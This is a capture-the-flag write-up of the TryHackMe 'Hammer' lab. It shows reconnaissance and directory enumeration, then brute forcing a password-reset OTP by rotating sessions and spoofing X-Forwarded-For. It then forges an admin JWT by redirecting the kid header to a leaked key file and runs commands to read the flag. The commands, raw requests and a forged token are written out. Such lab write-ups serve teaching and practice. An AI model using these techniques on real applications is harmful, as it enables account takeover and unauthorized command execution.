# THM — Hammer — Write-up

**Lab / Purpose:** TryHackMe — Hammer (web exploitation → command execution → privilege escalation).  
**Author:** *Omar Sherbiny / 0xAstar*  
**Date:** *2025-10-01*

---

## Executive summary

We identified a custom web application running on port 1337 with a vulnerable password reset mechanism. Through directory enumeration using a discovered naming convention, we accessed system logs that revealed a valid user email. The password reset functionality used a 4-digit OTP with bypassable rate limiting, allowing us to brute force the recovery code. After successfully resetting the password and gaining access to the application, we discovered a command execution interface that provided our initial foothold.

This report documents the reconnaissance, web exploitation, and initial access phases of the attack chain.

---

## 1 — Reconnaissance

### 1.1 Initial Nmap scan

```bash
nmap -sC -sV -vv -oA hammer 10.10.234.16
```

**Findings:**

- `22/tcp` → SSH (OpenSSH with RSA, ECDSA, and ED25519 host keys)

**Note:** Only SSH was initially discovered, which was unusual for a web-focused challenge.

### 1.2 Comprehensive port scan

```bash
sudo nmap -sS -p- -T4 10.10.234.16
```

**Additional findings:**

- `1337/tcp` → waste service

---

## 2 — Web application analysis

### 2.1 Initial web interface assessment

Accessing port 1337 revealed a login page with standard username/password fields.

### 2.2 Source code analysis

Examining the HTML source code revealed a developer comment:

```html
<!-- Dev Note: Directory naming convention must be hmr_DIRECTORY_NAME -->
```

This suggested a specific directory structure that could be exploited during enumeration.

---

## 3 — Directory enumeration

### 3.1 Standard enumeration

```bash
gobuster dir -u http://10.10.234.16:1337 -w DirBuster-2007_directory-list-2.3-medium.txt
```

**Result:** Limited findings with mostly inaccessible endpoints.

### 3.2 Targeted enumeration with naming convention

Based on the discovered naming convention, we modified our wordlist to prepend `hmr_` to each directory name:

**Discovered endpoints:**

```
/hmr_images           (Status: 301)
/hmr_css              (Status: 301) 
/hmr_js               (Status: 301)
/hmr_logs             (Status: 301)
```

---

## 4 — Log file analysis

### 4.1 Accessing system logs

```
http://10.10.234.16:1337/hmr_logs/error.logs
```

### 4.2 Credential discovery

The error logs contained valuable information including authentication failures:

```
[Mon Aug 19 12:03:45.765432 2024] [authz_core:error] [pid 12348:tid 139999999999996] [client 192.168.1.20:37254] AH01627: client denied by server configuration: /etc/shadow
[Mon Aug 19 12:06:18.432109 2024] [authz_core:error] [pid 12351:tid 139999999999993] [client 192.168.1.30:40232] AH01617: user tester@hammer.thm: authentication failure for "/admin-login": Invalid email address
```

**Key finding:** Valid email address `tester@hammer.thm`

---

## 5 — Password reset exploitation

### 5.1 Reset mechanism analysis

The password reset functionality implemented a 4-digit OTP system. Initial testing revealed:

- Rate limiting was implemented (`Rate-Limit-Pending: 8` header)
- Each request generated a new `PHPSESSID`
- Rate limiting appeared to be session-based, not email-based

### 5.2 Rate limiting bypass techniques

**Method 1: Session rotation**

- Use a list of hard-coded OTPs
- Generate new session for each attempt
- Bypass rate limits by trying the 8 OTPs for each session till we get a match
  
  [bf-rotation-hammer.py](https://github.com/Omar-Fares13/security-writeups/tree/main/writeups/thm-hammer/bf-rotation-hammer.py)

**Method 2: IP spoofing** 

- Use `X-Forwarded-For` header to bypass IP-based rate limiting
- Single session can handle ~1000 requests within 180-second timeout
- So we write a script with 10 threads each handle 1000 different requests
  
  [concurrent-x-forwarded-hammer.py](https://github.com/Omar-Fares13/security-writeups/tree/main/writeups/thm-hammer/bf-rotation-hammer.py)

Both solution gave me a session but the second one is way more faster and guaranteed as the first solution took around 40 minutes of brute forcing.

### 5.4 Successful authentication

After brute forcing, the correct OTP was discovered, allowing us to get a session and change the password by using the phpsessid obtained with this request:

```http
POST /reset_password.php HTTP/1.1
Host: 10.10.234.16:1337
Content-Length: 39
Cache-Control: max-age=0
Accept-Language: en-US,en;q=0.9
Origin: http://10.10.234.16:1337
Content-Type: application/x-www-form-urlencoded
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://10.10.234.16:1337/reset_password.php
Accept-Encoding: gzip, deflate, br
Cookie: PHPSESSID=session_obtained_here
Connection: keep-alive

new_password=pass&confirm_password=pass
```

---

## 6 — Initial foothold

### 6.1 Application access

Successfully logged into the web application using the reset credentials.

### 6.2 Command execution interface

The application contained a page with a command execution field, and also **the first flag**

## 7 — JWT token analysis and privilege escalation

### 7.1 Session management challenges

Upon gaining access to the application, we encountered frequent session timeouts occurring approximately every 20 seconds. To maintain persistent access, we utilized Burp Suite Repeater for command execution.

### 7.2 Command execution limitations

Initial command execution attempts revealed severe restrictions:

```json
POST /execute_command.php HTTP/1.1
Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiIsImtpZCI6Ii92YXIvd3d3L215a2V5LmtleSJ9...

{"command":"ls"}
```

**Findings:**

- Only the `ls` command was permitted for regular users
- All other commands returned `"error":"Command not allowed"`
- Application used JWT-based authorization

### 7.3 Cryptographic key discovery

The `ls` command output revealed an interesting file:

```json
{"output":"188ade1.key\ncomposer.json\nconfig.php\ndashboard.php\nexecute_command.php\nhmr_css\nhmr_images\nhmr_js\nhmr_logs\nindex.php\nlogout.php\nreset_password.php\nvendor\n"}
```

Accessing `http://10.10.234.16:1337/188ade1.key`:

```
56058354efb3daa97ebab00fabd7a7d7
```

### 7.4 JWT token structure analysis

Decoding the authorization token revealed:

**Header:**

```json
{
  "typ": "JWT",
  "alg": "HS256",
  "kid": "/var/www/mykey.key"
}
```

**Payload:**

```json
{
  "iss": "http://hammer.thm",
  "aud": "http://hammer.thm",
  "iat": 1759304653,
  "exp": 1759308253,
  "data": {
    "user_id": 1,
    "email": "tester@hammer.thm",
    "role": "user"
  }
}
```

**Key observations:**

- Role-based access control implemented via `"role": "user"`
- Key ID (`kid`) parameter references signing key location
- Standard JWT structure with expiration timing

---

## 8 — JWT manipulation attack

### 8.1 Token forgery strategy

We identified two critical vulnerabilities:

1. **Key disclosure:** The signing key was accessible via web request
2. **Key ID manipulation:** The `kid` parameter could be modified to reference our discovered key

### 8.2 Malicious token construction

**Modified Header:**

```json
{
  "typ": "JWT",
  "alg": "HS256",
  "kid": "/var/www/html/188ade1.key"
}
```

**Modified Payload:**

```json
{
  "iss": "http://hammer.thm",
  "aud": "http://hammer.thm",
  "iat": 1759304653,
  "exp": 1759308253,
  "data": {
    "user_id": 1,
    "email": "tester@hammer.thm",
    "role": "admin"
  }
}
```

### 8.3 Token signing and validation

Using the discovered key `56058354efb3daa97ebab00fabd7a7d7`, we generated:

```
eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiIsImtpZCI6Ii92YXIvd3d3L2h0bWwvMTg4YWRlMS5rZXkifQ.eyJpc3MiOiJodHRwOi8vaGFtbWVyLnRobSIsImF1ZCI6Imh0dHA6Ly9oYW1tZXIudGhtIiwiaWF0IjoxNzU5MzA0NjUzLCJleHAiOjE3NTkzMDgyNTMsImRhdGEiOnsidXNlcl9pZCI6MSwiZW1haWwiOiJ0ZXN0ZXJAaGFtbWVyLnRobSIsInJvbGUiOiJhZG1pbiJ9fQ.DvmHHQFrj7Wz1wczQzWTYvsHKHd-lErdj2UAGzqGqs4
```

---

## 9 — Administrative access and final exploitation

### 9.1 Privilege validation

Testing the forged token with `whoami`:

```json
POST /execute_command.php HTTP/1.1
Authorization: Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiIsImtpZCI6Ii92YXIvd3d3L2h0bWwvMTg4YWRlMS5rZXkifQ...

{"command":"whoami"}
```

**Response:**

```json
{"output":"www-data\n"}
```

**Result:** Administrative privileges confirmed — unrestricted command execution achieved.

### 9.2 Final flag capture

```json
{"command":"cat /home/ubuntu/flag.txt"}
```

**Success:** Second and final flag retrieved from `/home/ubuntu/flag.txt`.
